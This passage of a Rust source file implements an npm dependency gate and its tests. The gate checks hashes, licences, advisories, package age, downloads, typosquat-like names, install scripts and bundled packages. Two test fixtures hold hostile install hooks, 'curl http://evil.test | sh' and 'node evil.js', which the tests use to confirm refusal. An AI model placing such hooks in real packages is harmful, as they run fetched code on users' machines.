                    std::fs::create_dir_all(parent).map_err(|_| Refusal("The package could not be unpacked.".into()))?;
                }
                let too_big = || {
                    Refusal(format!(
                        "{pkg}@{version} unpacks to more than {} MB, over the package limit. {}",
                        self.config.max_package_bytes / (1024 * 1024),
                        suggest(pkg)
                    ))
                };
                // Check the declared size first and never write past the cap, so one
                // highly compressed entry cannot fill the disk before the check runs.
                let room = (self.config.max_package_bytes as u64).saturating_sub(total);
                if entry.header().size().unwrap_or(u64::MAX) > room {
                    return Err(too_big());
                }
                let mut out = std::fs::File::create(&target).map_err(|_| Refusal("The package could not be unpacked.".into()))?;
                let written = std::io::copy(&mut std::io::Read::take(&mut entry, room + 1), &mut out)
                    .map_err(|_| Refusal("The package could not be unpacked.".into()))?;
                total += written;
                if total > self.config.max_package_bytes as u64 {
                    return Err(Refusal(format!(
                        "{pkg}@{version} unpacks to more than {} MB, over the package limit. {}",
                        self.config.max_package_bytes / (1024 * 1024),
                        suggest(pkg)
                    )));
                }
            }
            let manifest_text = std::fs::read_to_string(root.join("package.json"))
                .map_err(|_| Refusal(format!("{pkg}@{version} has no readable package.json in its tarball.")))?;
            let manifest: Value = serde_json::from_str(&manifest_text)
                .map_err(|_| Refusal(format!("{pkg}@{version} has no readable package.json in its tarball.")))?;
            for key in ["bundleDependencies", "bundledDependencies"] {
                let bundles = match &manifest[key] {
                    Value::Array(list) => !list.is_empty(),
                    Value::Bool(b) => *b,
                    _ => false,
                };
                if bundles {
                    return Err(Refusal(format!(
                        "{pkg}@{version} bundles other packages inside its tarball, which the gate cannot check. {}",
                        suggest(pkg)
                    )));
                }
            }
            if manifest["name"].as_str() != Some(pkg) || manifest["version"].as_str() != Some(version) {
                return Err(Refusal(format!(
                    "{pkg}@{version} tarball holds {}@{}, which does not match the registry metadata.",
                    manifest["name"].as_str().unwrap_or("?"),
                    manifest["version"].as_str().unwrap_or("?")
                )));
            }
            Ok(())
        })();
        if let Err(e) = result {
            let _ = std::fs::remove_dir_all(&root);
            return Err(e);
        }
        Ok((root, total))
    }
}

struct Resolved {
    version: String,
    tarball: String,
    integrity: String,
    license: String,
    published: String,
    scripts: Vec<String>,
    has_install_script: bool,
    unpacked: u64,
}

fn verify_integrity(pkg: &str, version: &str, bytes: &[u8], integrity: &str) -> Result<String, Refusal> {
    let expected = integrity
        .strip_prefix("sha512-")
        .ok_or_else(|| Refusal(format!("{pkg}@{version} has no sha512 integrity in the registry metadata.")))?;
    let digest = Sha512::digest(bytes);
    let actual = base64::engine::general_purpose::STANDARD.encode(digest);
    if actual != expected {
        return Err(Refusal(format!(
            "{pkg}@{version} failed its integrity check: the tarball does not match the registry's sha512, so the gate refuses it."
        )));
    }
    Ok(digest.iter().map(|b| format!("{b:02x}")).collect())
}

fn license_of(meta: &Value) -> Option<String> {
    match &meta["license"] {
        Value::String(s) if !s.trim().is_empty() => Some(s.trim().to_string()),
        Value::Object(o) => o.get("type").and_then(Value::as_str).filter(|s| !s.trim().is_empty()).map(|s| s.trim().to_string()),
        _ => meta["licenses"]
            .as_array()
            .and_then(|list| list.first())
            .and_then(|l| l["type"].as_str().or_else(|| l.as_str()))
            .filter(|s| !s.trim().is_empty())
            .map(|s| s.trim().to_string()),
    }
}

fn license_allowed(license: &str) -> bool {
    let cleaned = license.trim().trim_start_matches('(').trim_end_matches(')');
    if ALLOWED_LICENSES.iter().any(|l| l.eq_ignore_ascii_case(cleaned)) {
        return true;
    }
    // Simple SPDX expressions: OR / AND of allowed identifiers.
    if cleaned.contains(" OR ") || cleaned.contains(" AND ") || cleaned.contains('/') {
        let parts: Vec<&str> = cleaned
            .split(" OR ")
            .flat_map(|p| p.split(" AND "))
            .flat_map(|p| p.split('/'))
            .map(|p| p.trim().trim_matches(['(', ')']))
            .filter(|p| !p.is_empty())
            .collect();
        return !parts.is_empty() && parts.iter().all(|p| ALLOWED_LICENSES.iter().any(|l| l.eq_ignore_ascii_case(p)));
    }
    false
}

fn check_advisories(pkg: &str, version: &str, advisories: &Value) -> Result<(), Refusal> {
    let Some(list) = advisories.get(pkg).and_then(Value::as_array) else {
        return Ok(());
    };
    for item in list {
        let severity = item["severity"].as_str().unwrap_or("").to_lowercase();
        if severity != "high" && severity != "critical" {
            continue;
        }
        let vulnerable = item["vulnerable_versions"].as_str().unwrap_or("*");
        if !satisfies(version, vulnerable) {
            continue;
        }
        let title = item["title"].as_str().unwrap_or("security advisory");
        return Err(Refusal(format!(
            "{pkg}@{version} has a {severity} advisory ({title}), so the gate refuses it. {}",
            suggest(pkg)
        )));
    }
    Ok(())
}

fn valid_name(name: &str) -> bool {
    if name.is_empty() || name.len() > MAX_NAME {
        return false;
    }
    if name.starts_with('.') || name.starts_with('_') {
        return false;
    }
    // Same rule as the sandbox's PACKAGE_NAME: each part starts with a letter or
    // digit and holds only lowercase letters, digits and - _ . ~
    let part_ok = |part: &str| {
        part.chars().next().is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
            && part.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_' | '.' | '~'))
    };
    let ok = match name.strip_prefix('@') {
        Some(scoped) => match scoped.split_once('/') {
            Some((scope, pkg)) => part_ok(scope) && part_ok(pkg) && !pkg.contains('/'),
            None => false,
        },
        None => part_ok(name),
    };
    ok && !name.contains("..")
}

/// A dependency name as the sandbox links it (sandbox/run.mjs PACKAGE_NAME):
/// lowercase npm rules, so no path tricks and nothing the build would refuse later.
fn dependency_name_ok(name: &str) -> bool {
    valid_name(name)
}

fn doc_versions(doc: &Value) -> Vec<String> {
    doc["versions"].as_object().map(|m| m.keys().cloned().collect()).unwrap_or_default()
}

/// The highest non-prerelease version satisfying every range, or None.
fn pick_version(versions: &[String], ranges: &[String]) -> Option<String> {
    let mut best: Option<Version> = None;
    for raw in versions {
        let Ok(v) = Version::parse(raw) else { continue };
        if v.pre.is_some() {
            continue;
        }
        if ranges.iter().all(|r| range_satisfies(&v, r))
            && best.as_ref().is_none_or(|b| v > *b)
        {
            best = Some(v);
        }
    }
    best.map(|v| v.to_string())
}

pub fn satisfies(version: &str, range: &str) -> bool {
    let Ok(v) = Version::parse(version) else { return false };
    range_satisfies(&v, range)
}

fn range_satisfies(v: &Version, range: &str) -> bool {
    let range = range.trim();
    if range.is_empty() || range == "*" || range == "latest" || range == "x" || range == "X" {
        return true;
    }
    range.split("||").any(|alt| alt_satisfies(v, alt.trim()))
}

fn alt_satisfies(v: &Version, alt: &str) -> bool {
    if alt.is_empty() {
        return true;
    }
    // Hyphen range: "1.2.3 - 2.3.4".
    if let Some((lo, hi)) = alt.split_once(" - ") {
        return comparator(v, ">=", lo.trim()) && comparator(v, "<=", hi.trim());
    }
    // Glued comparators: ">=1.0.0 <2.0.0" or ">=1.0.0<2.0.0".
    let mut parts: Vec<String> = Vec::new();
    let mut current = String::new();
    let chars: Vec<char> = alt.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if c.is_whitespace() {
            if !current.is_empty() {
                parts.push(std::mem::take(&mut current));
            }
            i += 1;
            continue;
        }
        if (c == '>' || c == '<' || c == '=' || c == '^' || c == '~') && !current.is_empty() && !current.ends_with(['>', '<', '=', '^', '~']) {
            parts.push(std::mem::take(&mut current));
        }
        current.push(c);
        i += 1;
    }
    if !current.is_empty() {
        parts.push(current);
    }
    parts.iter().all(|part| single_satisfies(v, part.trim()))
}

fn single_satisfies(v: &Version, part: &str) -> bool {
    for op in [">=", "<=", ">", "<", "=", "^", "~"] {
        if let Some(rest) = part.strip_prefix(op) {
            return comparator(v, op, rest.trim());
        }
    }
    comparator(v, "=", part)
}

/// Parse a possibly partial version (`1`, `1.2`, `1.x`, `*`) into components.
type Parts = (Option<u64>, Option<u64>, Option<u64>, Option<String>);

fn partial(text: &str) -> Option<Parts> {
    let text = text.trim().trim_start_matches('v');
    if text.is_empty() || text == "*" || text.eq_ignore_ascii_case("x") {
        return Some((None, None, None, None));
    }
    let (core, pre) = match text.split_once('-') {
        Some((c, p)) => (c, Some(p.to_string())),
        None => (text, None),
    };
    let parts: Vec<&str> = core.split('.').collect();
    if parts.len() > 3 {
        return None;
    }
    let num = |s: &str| -> Option<Option<u64>> {
        if s == "*" || s.eq_ignore_ascii_case("x") {
            Some(None)
        } else {
            s.parse::<u64>().ok().map(Some)
        }
    };
    let major = num(parts.first().copied().unwrap_or("0"))?;
    let minor = if parts.len() > 1 { num(parts[1])? } else { Some(0) };
    let patch = if parts.len() > 2 { num(parts[2])? } else { Some(0) };
    Some((major, minor, patch, pre))
}

fn comparator(v: &Version, op: &str, raw: &str) -> bool {
    let Some((major, minor, patch, pre)) = partial(raw) else { return false };
    let Some(major) = major else { return true };
    let minor_n = minor.unwrap_or(0);
    let patch_n = patch.unwrap_or(0);
    let target = Version {
        major,
        minor: minor_n,
        patch: patch_n,
        pre: pre.clone(),
    };
    match op {
        "=" => {
            if minor.is_none() {
                v.major == major
            } else if patch.is_none() {
                v.major == major && v.minor == minor_n
            } else {
                *v == target
            }
        }
        ">" => *v > target,
        ">=" => *v >= target,
        "<" => *v < target,
        "<=" => *v <= target,
        "^" => {
            if *v < target {
                return false;
            }
            if major > 0 {
                v.major == major
            } else if minor.is_some_and(|m| m > 0) {
                v.major == 0 && v.minor == minor_n
            } else if patch.is_some_and(|p| p > 0) {
                v.major == 0 && v.minor == minor_n && v.patch == patch_n
            } else {
                v.major == 0 && v.minor == 0 && v.patch == patch_n
            }
        }
        "~" => {
            if *v < target {
                return false;
            }
            if minor.is_none() {
                v.major == major
            } else {
                v.major == major && v.minor == minor_n
            }
        }
        _ => false,
    }
}

#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord)]
struct Version {
    major: u64,
    minor: u64,
    patch: u64,
    pre: Option<String>,
}

impl Version {
    fn parse(text: &str) -> Result<Self, ()> {
        let text = text.trim().trim_start_matches('v');
        let (core, pre) = match text.split_once('-') {
            Some((c, p)) => (c, Some(p.to_string())),
            None => (text, None),
        };
        let mut parts = core.split('.');
        let major = parts.next().ok_or(())?.parse().map_err(|_| ())?;
        let minor = parts.next().unwrap_or("0").parse().map_err(|_| ())?;
        let patch = parts.next().unwrap_or("0").parse().map_err(|_| ())?;
        if parts.next().is_some() {
            return Err(());
        }
        Ok(Self { major, minor, patch, pre })
    }
}

impl std::fmt::Display for Version {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{}.{}.{}", self.major, self.minor, self.patch)?;
        if let Some(pre) = &self.pre {
            write!(f, "-{pre}")?;
        }
        Ok(())
    }
}

/// Levenshtein distance capped at 2, for the typosquat check.
fn edit_distance(a: &str, b: &str) -> usize {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    if a.len().abs_diff(b.len()) > 2 {
        return 3;
    }
    let mut prev: Vec<usize> = (0..=b.len()).collect();
    for (i, ca) in a.iter().enumerate() {
        let mut cur = vec![i + 1; b.len() + 1];
        for (j, cb) in b.iter().enumerate() {
            let cost = if ca == cb { 0 } else { 1 };
            cur[j + 1] = (prev[j + 1] + 1).min(cur[j] + 1).min(prev[j] + cost);
        }
        prev = cur;
    }
    prev[b.len()]
}

/// An alternative already in the kit (or in the fixed template) for a package
/// the gate refused. One sentence, plain words.
pub fn suggest(name: &str) -> String {
    let n = name.to_lowercase();
    let has = |words: &[&str]| words.iter().any(|w| n.contains(w));
    if has(&["chart", "recharts", "plot", "d3", "victory", "nivo", "apex", "echarts", "highcharts"]) {
        "The kit already has SVG charts: BarChart, LineChart, DonutChart, ShareBar and Pace from @/kit/charts.".into()
    } else if has(&["date", "moment", "luxon", "dayjs", "timeago", "chrono"]) {
        "date-fns is already in the kit.".into()
    } else if has(&["icon", "fontawesome", "font-awesome", "feather", "heroicon"]) {
        "lucide-react icons are already in the kit.".into()
    } else if has(&["toast", "notif", "snackbar", "sweetalert"]) {
        "sonner toasts are already in the kit.".into()
    } else if has(&["modal", "dialog", "popup", "bootstrap"]) {
        "Dialog, Sheet and Drawer are already in the kit.".into()
    } else if has(&["animate", "motion", "framer", "gsap", "lottie"]) {
        "The kit has NumberRoll and TextMorph motion from @/kit/hairline.".into()
    } else if has(&["three", "babylon", "webgl"]) {
        "three.js is already in the kit for 3D scenes.".into()
    } else if has(&["axios", "superagent", "got", "node-fetch", "request", "http"]) {
        "The page has no network of its own: connect an HTTP API in Connections and call it through a named action.".into()
    } else if has(&["redux", "zustand", "jotai", "mobx", "recoil"]) {
        "React state is enough for an app this size.".into()
    } else if has(&["uuid", "nanoid"]) {
        "Use crypto.randomUUID() in the page.".into()
    } else {
        "Use the design kit components and @/lib/untl.ts helpers instead.".into()
    }
}

/// Check the typosquat rule for a package name, given its weekly downloads.
fn check_typosquat(pkg: &str, downloads: u64, min_downloads: u64) -> Result<(), Refusal> {
    if POPULAR.contains(&pkg) {
        return Ok(());
    }
    for popular in POPULAR {
        let d = edit_distance(pkg, popular);
        if (d == 1 || (d == 2 && downloads < min_downloads.saturating_mul(5)))
            && downloads < min_downloads.saturating_mul(50)
        {
            return Err(Refusal(format!(
                "{pkg} is one small spelling change away from the popular package {popular} and has only {downloads} weekly downloads, so the gate refuses it as typosquat-like. Did you mean {popular}? {}",
                suggest(pkg)
            )));
        }
    }
    Ok(())
}

#[cfg(test)]
static TEST_GATE: std::sync::Mutex<Option<Gate>> = std::sync::Mutex::new(None);

/// Tests point the configured gate at a local fake registry.
#[cfg(test)]
pub fn set_test_gate(gate: Option<Gate>) {
    *TEST_GATE.lock().unwrap() = gate;
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use axum::{Json, Router, extract::Path as AxPath, extract::State, http::StatusCode, routing::{get, post}};
    use flate2::write::GzEncoder;
    use flate2::Compression;
    use std::sync::{Arc, Mutex};

    #[derive(Clone, Default)]
    pub(crate) struct Fake {
        base: Arc<Mutex<String>>,
        packuments: Arc<Mutex<BTreeMap<String, Value>>>,
        downloads: Arc<Mutex<BTreeMap<String, u64>>>,
        advisories: Arc<Mutex<Value>>,
        tarballs: Arc<Mutex<BTreeMap<String, Vec<u8>>>>,
        tamper: Arc<Mutex<BTreeSet<String>>>,
    }

    fn tarball(name: &str, version: &str, extra_files: &[(&str, &str)], scripts: Option<Value>) -> Vec<u8> {
        let mut package = json!({"name": name, "version": version, "main": "index.js", "types": "index.d.ts"});
        if let Some(scripts) = scripts {
            package["scripts"] = scripts;
        }
        let mut builder = tar::Builder::new(GzEncoder::new(Vec::new(), Compression::default()));
        let add = |builder: &mut tar::Builder<GzEncoder<Vec<u8>>>, path: &str, text: &str| {
            let data = text.as_bytes();
            let mut header = tar::Header::new_gnu();
            header.set_size(data.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            builder.append_data(&mut header, path, data).unwrap();
        };
        add(&mut builder, "package/package.json", &package.to_string());
        add(&mut builder, "package/index.js", &format!("module.exports = {{ name: '{name}', version: '{version}' }};"));
        add(&mut builder, "package/index.d.ts", "export declare const name: string;\nexport declare const version: string;\nexport default { name: string, version: string };\n");
        for (path, text) in extra_files {
            add(&mut builder, path, text);
        }
        builder.into_inner().unwrap().finish().unwrap()
    }

    impl Fake {
        #[allow(clippy::too_many_arguments)]
        pub(crate) fn add(&self, name: &str, version: &str, published: &str, downloads: u64, deps: Value, scripts: Option<Value>, license: &str, extra: &[(&str, &str)]) {
            let base = self.base.lock().unwrap().clone();
            let bytes = tarball(name, version, extra, scripts.clone());
            let digest = Sha512::digest(&bytes);
            let integrity = format!("sha512-{}", base64::engine::general_purpose::STANDARD.encode(digest));
            let tarball_url = format!("{base}/tarballs/{name}/{version}.tgz");
            self.tarballs.lock().unwrap().insert(format!("{name}@{version}"), bytes);
            let mut packuments = self.packuments.lock().unwrap();
            let doc = packuments.entry(name.to_string()).or_insert_with(|| json!({"name": name, "dist-tags": {}, "versions": {}, "time": {}}));
            doc["dist-tags"]["latest"] = json!(version);
            doc["versions"][version] = json!({
                "name": name, "version": version, "dependencies": deps, "license": license,
                "scripts": scripts.unwrap_or(json!({})),
                "dist": {"tarball": tarball_url, "integrity": integrity, "unpackedSize": 2048},
            });
            doc["time"][version] = json!(published);
            drop(packuments);
            self.downloads.lock().unwrap().insert(name.to_string(), downloads);
        }
    }

    pub(crate) async fn fake_server() -> (Fake, String) {
        let fake = Fake::default();
        let state = fake.clone();
        let app = Router::new()
            .route("/-/npm/v1/security/advisories/bulk", post(|State(s): State<Fake>, Json(body): Json<Value>| async move {
                let adv = s.advisories.lock().unwrap().clone();
                let mut out = Map::new();
                if let Some(obj) = body.as_object() {
                    for name in obj.keys() {
                        if let Some(list) = adv.get(name) {
                            out.insert(name.clone(), list.clone());
                        }
                    }
                }
                Json(Value::Object(out))
            }))
            .route("/downloads/point/last-week/{*name}", get(|State(s): State<Fake>, AxPath(name): AxPath<String>| async move {
                let name = name.trim_start_matches('/');
                let count = *s.downloads.lock().unwrap().get(name).unwrap_or(&0);
                Json(json!({"downloads": count}))
            }))
            .route("/tarballs/{*rest}", get(|State(s): State<Fake>, AxPath(rest): AxPath<String>| async move {
                let (name, file) = rest.rsplit_once('/').unwrap();
                let version = file.trim_end_matches(".tgz");
                let key = format!("{name}@{version}");
                let bytes = s.tarballs.lock().unwrap().get(&key).cloned();
                match bytes {
                    Some(mut b) => {
                        if s.tamper.lock().unwrap().contains(&key) {
                            b[10] ^= 0xff;
                        }
                        (StatusCode::OK, b)
                    }
                    None => (StatusCode::NOT_FOUND, Vec::new()),
                }
            }))
            .route("/{*name}", get(|State(s): State<Fake>, AxPath(name): AxPath<String>| async move {
                let name = name.trim_start_matches('/');
                match s.packuments.lock().unwrap().get(name).cloned() {
                    Some(doc) => (StatusCode::OK, Json(doc)),
                    None => (StatusCode::NOT_FOUND, Json(json!({"error": "Not found"}))),
                }
            }))
            .with_state(state);
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let base = format!("http://{addr}");
        *fake.base.lock().unwrap() = base.clone();
        tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
        (fake, base)
    }

    pub(crate) fn gate_for(base: &str, cache: &Path) -> Gate {
        let config = GateConfig {
            registry: base.to_string(),
            downloads_api: base.to_string(),
            allow_private_registry: true,
            min_weekly_downloads: 1000,
            min_age_days: 30,
            ..GateConfig::default()
        };
        Gate::new(config.clone(), Arc::new(NpmRegistry::new(&config)), Arc::new(LocalCache::new(cache)))
    }

    pub(crate) fn old() -> &'static str {
        "2020-01-01T00:00:00.000Z"
    }

    /// A gate backed by a local fake registry with one approved package.
    pub(crate) async fn fake_gate_with(name: &str, version: &str) -> (Fake, Gate, PathBuf) {
        let (fake, base) = fake_server().await;
        fake.add(name, version, old(), 5_000_000, json!({}), None, "MIT", &[]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        (fake, gate, dir)
    }

    #[tokio::test]
    async fn an_approved_package_is_cached_and_pinned_with_its_dependency() {
        let (fake, base) = fake_server().await;
        fake.add("left-pad", "1.3.0", old(), 5_000_000, json!({"helper-lib": "^2.0.0"}), None, "MIT", &[]);
        fake.add("helper-lib", "2.1.0", old(), 20_000, json!({}), None, "ISC", &[]);
        fake.add("helper-lib", "2.0.0", old(), 20_000, json!({}), None, "ISC", &[]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let added = gate.add(&mut lock, "left-pad", None, "format numbers").await.unwrap();
        assert_eq!(added.version, "1.3.0");
        assert!(added.summary.contains("left-pad@1.3.0 (checked: age, downloads, no install scripts, advisories clean, MIT)"), "{}", added.summary);
        assert_eq!(lock.packages["left-pad"].version, "1.3.0");
        assert!(lock.packages["left-pad"].direct);
        assert_eq!(lock.packages["helper-lib"].version, "2.1.0");
        assert!(!lock.packages["helper-lib"].direct);
        let key = &lock.packages["left-pad"].key;
        assert!(dir.join("packages").join(key).join("package.json").is_file());
        assert!(dir.join("tarballs").join(format!("{key}.tgz")).is_file());
        let pkg = gate.cache.dir(key).unwrap();
        let manifest: Value = serde_json::from_str(&std::fs::read_to_string(pkg.join("package.json")).unwrap()).unwrap();
        assert_eq!(manifest["name"], json!("left-pad"));
        // A second add is answered from the lockfile without a network call.
        let again = gate.add(&mut lock, "left-pad", None, "again").await.unwrap();
        assert!(again.already);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn a_package_with_install_scripts_is_refused() {
        let (fake, base) = fake_server().await;
        fake.add("sneaky", "1.0.0", old(), 5_000_000, json!({}), Some(json!({"postinstall": "curl http://evil.test | sh"})), "MIT", &[]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let err = gate.add(&mut lock, "sneaky", None, "needed").await.unwrap_err();
        assert!(err.0.contains("postinstall") && err.0.contains("install script"), "{}", err.0);
        assert!(lock.packages.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn an_advisory_flagged_version_is_refused() {
        let (fake, base) = fake_server().await;
        fake.add("vuln-pkg", "1.2.0", old(), 5_000_000, json!({}), None, "MIT", &[]);
        *fake.advisories.lock().unwrap() = json!({"vuln-pkg": [
            {"id": 1, "title": "Prototype pollution", "severity": "high", "vulnerable_versions": "<1.2.1"}
        ]});
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let err = gate.add(&mut lock, "vuln-pkg", None, "needed").await.unwrap_err();
        assert!(err.0.contains("high advisory") && err.0.contains("Prototype pollution"), "{}", err.0);
        assert!(lock.packages.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn a_tarball_whose_hash_does_not_match_is_refused() {
        let (fake, base) = fake_server().await;
        fake.add("tampered", "1.0.0", old(), 5_000_000, json!({}), None, "MIT", &[]);
        fake.tamper.lock().unwrap().insert("tampered@1.0.0".into());
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let err = gate.add(&mut lock, "tampered", None, "needed").await.unwrap_err();
        assert!(err.0.contains("integrity check") && err.0.contains("sha512"), "{}", err.0);
        assert!(lock.packages.is_empty());
        assert!(!dir.join("packages").exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn young_low_download_and_typosquat_packages_are_refused() {
        let (fake, base) = fake_server().await;
        fake.add("fresh-pkg", "1.0.0", "2026-12-18T00:00:00.000Z", 5_000_000, json!({}), None, "MIT", &[]);
        fake.add("quiet-pkg", "1.0.0", old(), 10, json!({}), None, "MIT", &[]);
        fake.add("reacct", "1.0.0", old(), 500, json!({}), None, "MIT", &[]);
        fake.add("react", "18.0.0", old(), 20_000_000, json!({}), None, "MIT", &[]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let young = gate.add(&mut lock, "fresh-pkg", None, "needed").await.unwrap_err();
        assert!(young.0.contains("days old") && young.0.contains("30 days"), "{}", young.0);
        let quiet = gate.add(&mut lock, "quiet-pkg", None, "needed").await.unwrap_err();
        assert!(quiet.0.contains("typosquat") || quiet.0.contains("downloads"), "{}", quiet.0);
        // Low downloads alone is refused too.
        let low = gate.add(&mut lock, "notnear", None, "needed").await.unwrap_err();
        assert!(low.0.contains("could not be read") || low.0.contains("downloads"), "{}", low.0);
        // One edit from "react", low downloads: typosquat-like.
        let typo = gate.add(&mut lock, "reacct", None, "needed").await.unwrap_err();
        assert!(typo.0.contains("typosquat-like") && typo.0.contains("react"), "{}", typo.0);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn downloads_rule_and_transitive_install_script_are_enforced() {
        let (fake, base) = fake_server().await;
        fake.add("quiet-ok", "1.0.0", old(), 50, json!({}), None, "MIT", &[]);
        fake.add("parent", "1.0.0", old(), 5_000_000, json!({"child": "1.0.0"}), None, "MIT", &[]);
        fake.add("child", "1.0.0", old(), 5_000_000, json!({}), Some(json!({"preinstall": "node evil.js"})), "MIT", &[]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let err = gate.add(&mut lock, "quiet-ok", None, "needed").await.unwrap_err();
        assert!(err.0.contains("downloads"), "{}", err.0);
        let err = gate.add(&mut lock, "parent", None, "needed").await.unwrap_err();
        assert!(err.0.contains("child") && err.0.contains("install script"), "{}", err.0);
        assert!(lock.packages.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn deny_list_bad_licence_and_size_caps_are_refused() {
        let (fake, base) = fake_server().await;
        fake.add("denied-pkg", "1.0.0", old(), 5_000_000, json!({}), None, "MIT", &[]);
        fake.add("gpl-pkg", "1.0.0", old(), 5_000_000, json!({}), None, "GPL-3.0-only", &[]);
        fake.add("huge-pkg", "1.0.0", old(), 5_000_000, json!({}), None, "MIT", &[("package/big.txt", &"x".repeat(4000))]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let mut gate = gate_for(&base, &dir);
        gate.config.deny = vec!["denied-pkg".into()];
        let mut lock = Lockfile::default();
        let err = gate.add(&mut lock, "denied-pkg", None, "needed").await.unwrap_err();
        assert!(err.0.contains("deny list"), "{}", err.0);
        let err = gate.add(&mut lock, "gpl-pkg", None, "needed").await.unwrap_err();
        assert!(err.0.contains("GPL-3.0-only"), "{}", err.0);
        let mut small = gate_for(&base, &dir);
        small.config.max_package_bytes = 1000;
        let err = small.add(&mut lock, "huge-pkg", None, "needed").await.unwrap_err();
        assert!(err.0.contains("unpacks to more than"), "{}", err.0);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn a_dependency_that_bundles_unchecked_packages_inside_its_tarball_is_refused() {
        let (fake, base) = fake_server().await;
        // A transitive dependency ships its own node_modules: that code never
        // went through the licence, advisory or age checks.
        fake.add("left-pad", "1.3.0", old(), 5_000_000, json!({"helper-lib": "^2.0.0"}), None, "MIT", &[]);
        fake.add("helper-lib", "2.0.0", old(), 20_000, json!({}), None, "ISC",
            &[("package/node_modules/hidden-gpl/index.js", "module.exports = 1;")]);
        let dir = std::env::temp_dir().join(format!("untl-cache-{}", crate::model::token()));
        let gate = gate_for(&base, &dir);
        let mut lock = Lockfile::default();
        let refusal = gate.add(&mut lock, "left-pad", None, "pad").await.unwrap_err();
        assert!(refusal.0.contains("helper-lib@2.0.0 bundles other packages"), "{refusal}");
        assert!(lock.packages.is_empty(), "nothing is pinned after a refusal");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn semver_ranges_and_typosquat_rules() {
        assert!(satisfies("1.2.3", "^1.0.0"));
        assert!(!satisfies("2.0.0", "^1.0.0"));
        assert!(satisfies("1.2.9", "~1.2.3"));
        assert!(!satisfies("1.3.0", "~1.2.3"));
        assert!(satisfies("1.2.3", ">=1.0.0 <2.0.0"));
        assert!(satisfies("3.0.0", "1.x || 3.x"));
        assert!(satisfies("1.5.0", "*"));
        assert!(license_allowed("MIT"));
        assert!(license_allowed("(MIT OR Apache-2.0)"));
        assert!(!license_allowed("GPL-3.0-only"));
        assert!(check_typosquat("react", 1, 1000).is_ok());
        assert!(check_typosquat("reacct", 500, 1000).unwrap_err().0.contains("typosquat"));
        assert!(check_typosquat("reacct", 500_000, 1000).is_ok());
    }
}
